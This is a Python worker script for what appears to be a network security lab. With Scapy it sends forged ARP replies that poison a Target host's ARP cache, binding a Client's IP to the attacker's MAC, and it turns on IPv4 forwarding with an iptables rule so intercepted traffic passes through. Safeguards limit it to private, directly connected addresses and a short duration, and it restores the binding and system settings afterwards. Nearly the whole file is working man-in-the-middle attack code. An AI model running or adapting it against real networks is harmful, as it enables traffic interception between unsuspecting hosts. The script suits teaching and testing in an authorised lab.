"""Bounded, one-way ARP lab: Target's Client binding only; Linux IPv4 forwarding."""
import fcntl
import ipaddress
import json
import os
from pathlib import Path
import re
import subprocess
import sys
import time

from common import (main, event, result, check_stop, wait_stop, Cancelled,
                    PrerequisiteError)

SYSCTL = Path('/proc/sys/net/ipv4')
PRIVATE = tuple(map(ipaddress.IPv4Network, ('10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16')))


def command(*args):
    return subprocess.run(args, check=True, capture_output=True, text=True, timeout=0.6,
                          env={'PATH': '/usr/sbin:/usr/bin:/sbin:/bin', 'LC_ALL': 'C'})


def private_ip(value):
    ip = ipaddress.IPv4Address(value)
    if not any(ip in network for network in PRIVATE):
        raise ValueError('S2 requires private lab IPv4 addresses')
    return str(ip)


def mac(value):
    value = value.lower()
    if (not re.fullmatch(r'[0-9a-f]{2}(:[0-9a-f]{2}){5}', value)
            or value == '00:00:00:00:00:00' or int(value[:2], 16) & 1):
        raise ValueError('Expected a unicast MAC')
    return value


def limits(parameters):
    values = []
    for key, default, low, high in (('duration_sec', 8, 1, 15), ('interval_sec', 2, 1, 5), ('observe', 1, 0, 1)):
        value = parameters.get(key, default)
        if type(value) is not int or not low <= value <= high:
            raise ValueError(f'Invalid {key}')
        values.append(value)
    return values


def interface_for(config):
    target = private_ip(config['target']['ip'])
    peer = private_ip(config.get('arp', {}).get('client_ip', ''))
    local = private_ip(config.get('attacker_ip', ''))
    if len({target, peer, local}) != 3:
        raise ValueError('S2 needs three distinct IPv4 addresses')
    links = json.loads(command('ip', '-j', '-4', 'addr', 'show', 'up').stdout)
    chosen = config.get('arp', {}).get('interface', '')
    for link in links:
        iface = link['ifname']
        if chosen and chosen != iface:
            continue
        for addr in link.get('addr_info', []):
            if addr['local'] != local:
                continue
            network = ipaddress.IPv4Interface(f"{local}/{addr['prefixlen']}").network
            if not all(ipaddress.IPv4Address(ip) in network and ipaddress.IPv4Address(ip) not in
                       (network.network_address, network.broadcast_address) for ip in (target, peer)):
                continue
            for ip in (target, peer):
                route = json.loads(command('ip', '-j', 'route', 'get', ip).stdout)[0]
                if route.get('dev') != iface or route.get('gateway') or route.get('type') == 'local':
                    raise PrerequisiteError('S2 endpoints must be directly connected on the selected interface')
            gateways = json.loads(command('ip', '-j', 'route', 'show', 'default').stdout)
            if any(r.get('gateway') in (target, peer) for r in gateways):
                raise PrerequisiteError('S2 endpoints must not be the default gateway')
            layer2 = json.loads(command('ip', '-j', 'link', 'show', 'dev', iface).stdout)[0]
            return iface, local, mac(layer2['address']), target, peer
    raise PrerequisiteError('S2 requires HACKER_IP, SERVER_IP and S2_CLIENT_IP on the same local LAN')


def discover(scapy, iface, local, own_mac, ip, expected=''):
    check_stop()
    query = scapy.Ether(dst='ff:ff:ff:ff:ff:ff', src=own_mac) / scapy.ARP(
        op=1, psrc=local, hwsrc=own_mac, pdst=ip)
    answers, _ = scapy.srp(query, iface=iface, timeout=0.8, retry=0, multi=True, verbose=False)
    found = {mac(str(reply[scapy.ARP].hwsrc)) for _, reply in answers
             if reply.haslayer(scapy.ARP) and reply[scapy.ARP].op == 2
             and reply[scapy.ARP].psrc == ip and reply[scapy.ARP].pdst == local}
    if len(found) != 1 or own_mac in found:
        raise PrerequisiteError(f'S2 requires one unambiguous live MAC reply for {ip}')
    value = found.pop()
    if expected and value != mac(expected):
        raise PrerequisiteError(f'S2 live MAC for {ip} differs from the configured baseline')
    return value


class Forwarding:
    """Restore only settings this worker changed, including ip_forward side effects."""
    def __init__(self, iface, target, peer, target_mac, run_id):
        self.iface = iface
        self.saved = {}
        self.touched = False
        self.rule = ('-i', iface, '-o', iface, '-s', target, '-d', peer,
                     '-m', 'mac', '--mac-source', target_mac,
                     '-m', 'comment', '--comment', f'pbl4-s2-{run_id}', '-j', 'ACCEPT')
        self.rule_attempted = False

    def enable(self):
        paths = [SYSCTL / 'ip_forward']
        for directory in (SYSCTL / 'conf').iterdir():
            paths.extend(directory / key for key in ('forwarding', 'accept_redirects', 'send_redirects'))
        self.saved = {path: path.read_text().strip() for path in paths}
        self.touched = True
        forward = SYSCTL / 'ip_forward'
        if self.saved[forward] != '1':
            forward.write_text('1\n')
        # ip_forward may reset per-interface forwarding/redirect settings. Preserve unrelated interfaces.
        for path, value in self.saved.items():
            if path == forward or path == SYSCTL / 'conf/all/forwarding':
                continue
            desired = '1' if path == SYSCTL / 'conf' / self.iface / 'forwarding' else value
            if path.name == 'send_redirects' and path.parent.name in ('all', self.iface):
                desired = '0'
            if path.read_text().strip() != desired:
                path.write_text(desired + '\n')
        if forward.read_text().strip() != '1':
            raise PrerequisiteError('Could not enable IPv4 forwarding')
        self.rule_attempted = True
        command('iptables', '-w', '0', '-I', 'FORWARD', '1', *self.rule)
        command('iptables', '-w', '0', '-C', 'FORWARD', *self.rule)

    def restore(self):
        errors = []
        if self.rule_attempted:
            try:
                command('iptables', '-w', '0', '-D', 'FORWARD', *self.rule)
            except (OSError, subprocess.SubprocessError):
                # An insert can fail before creating anything. Verify absence before declaring cleanup failed.
                try:
                    command('iptables', '-w', '0', '-C', 'FORWARD', *self.rule)
                except subprocess.CalledProcessError as exc:
                    if exc.returncode != 1:
                        errors.append('forward_rule')
                except (OSError, subprocess.SubprocessError):
                    errors.append('forward_rule')
                else:
                    errors.append('forward_rule')
        if self.touched:
            # Restore global mode first, then per-interface settings reset by that transition.
            for path, value in self.saved.items():
                try:
                    if path.read_text().strip() != value:
                        path.write_text(value + '\n')
                    if path.read_text().strip() != value:
                        errors.append(str(path))
                except OSError:
                    errors.append(str(path))
        return errors


def run(config, scapy):
    duration, interval, observe = limits(config.get('parameters') or {})
    iface, local, own_mac, target, peer = interface_for(config)
    options = config['arp']
    target_mac = discover(scapy, iface, local, own_mac, target, options.get('target_mac', ''))
    peer_mac = discover(scapy, iface, local, own_mac, peer, options.get('client_mac', ''))
    if target_mac == peer_mac:
        raise PrerequisiteError('S2 endpoints have the same MAC; check proxy ARP or hotspot isolation')
    sender = scapy.conf.L2socket(iface=iface)
    forwarding = Forwarding(iface, target, peer, target_mac, config['run_id'])
    forged = scapy.Ether(src=own_mac, dst=target_mac) / scapy.ARP(
        op=2, hwsrc=own_mac, psrc=peer, hwdst=target_mac, pdst=target)
    # Use our Ethernet source on Wi-Fi. ARP hwsrc carries the real binding to restore.
    restored = scapy.Ether(src=own_mac, dst=target_mac) / scapy.ARP(
        op=2, hwsrc=peer_mac, psrc=peer, hwdst=target_mac, pdst=target)
    measurements = dict(traffic_mode='RAW_ARP_REPLY', interface=iface, target_ip=target,
                        client_ip=peer, target_mac=target_mac, client_mac=peer_mac, attacker_mac=own_mac,
                        send_calls_succeeded=0, restore_send_calls_succeeded=0,
                        target_cache_verified=False, forwarding_path_verified=False)
    attempted = False
    cancelled = False
    errors = []
    failure = None
    try:
        check_stop()
        config['cleanup_pending'] = True
        forwarding.enable()
        measurements['ip_forward_before'] = forwarding.saved[SYSCTL / 'ip_forward']
        event(config, 'progress', stage='ARP_BASELINE', measurements=measurements.copy())
        started = time.monotonic()
        deadline = started + duration
        while time.monotonic() < deadline:
            check_stop()
            attempted = True
            sender.send(forged)
            measurements['send_calls_succeeded'] += 1
            if observe:
                event(config, 'progress', stage='ARP_REPLY_SENT', measurements=measurements.copy())
            wait_stop(min(interval, max(0, deadline - time.monotonic())))
    except Cancelled:
        cancelled = True
    except Exception as exc:
        failure = exc
    finally:
        # Keep forwarding available while repairing the Target binding; ignore cancellation during repair.
        if attempted:
            for _ in range(6):
                try:
                    sender.send(restored)
                    measurements['restore_send_calls_succeeded'] += 1
                except Exception:
                    pass
                time.sleep(0.25)
            if measurements['restore_send_calls_succeeded'] == 0:
                errors.append('arp_restore')
        errors.extend(forwarding.restore())
        try:
            sender.close()
        except OSError:
            errors.append('sender_close')
        config['cleanup_pending'] = bool(errors)
    measurements['cleanup_errors'] = errors
    if failure:
        event(config, 'error', message=f'S2 {type(failure).__name__}; inspect local permissions and forwarding')
    return result('ARP send/restore operations finished. Verify Target ARP cache and connectivity independently.',
                  measurements, outcome='INCONCLUSIVE' if cancelled or errors or failure else 'OBSERVED',
                  cleanup_pending=bool(errors))


def execute(config):
    if not sys.platform.startswith('linux'):
        raise PrerequisiteError('Real S2 currently requires a Linux attacker (native or Docker)')
    try:
        import scapy.all as scapy
    except ImportError as exc:
        raise PrerequisiteError('Install attacker/requirements.txt (Scapy missing)') from exc
    # Independent controllers sharing a network namespace must not race sysctl restoration.
    namespace = os.stat('/proc/self/ns/net').st_ino
    descriptor = os.open(f'/tmp/pbl4-s2-{namespace}.lock', os.O_CREAT | os.O_RDWR | os.O_NOFOLLOW, 0o600)
    with os.fdopen(descriptor, 'w') as lock:
        try:
            fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except BlockingIOError as exc:
            raise PrerequisiteError('Another S2 worker is using this network namespace') from exc
        return run(config, scapy)


if __name__ == '__main__':
    sys.exit(main('S2', execute))
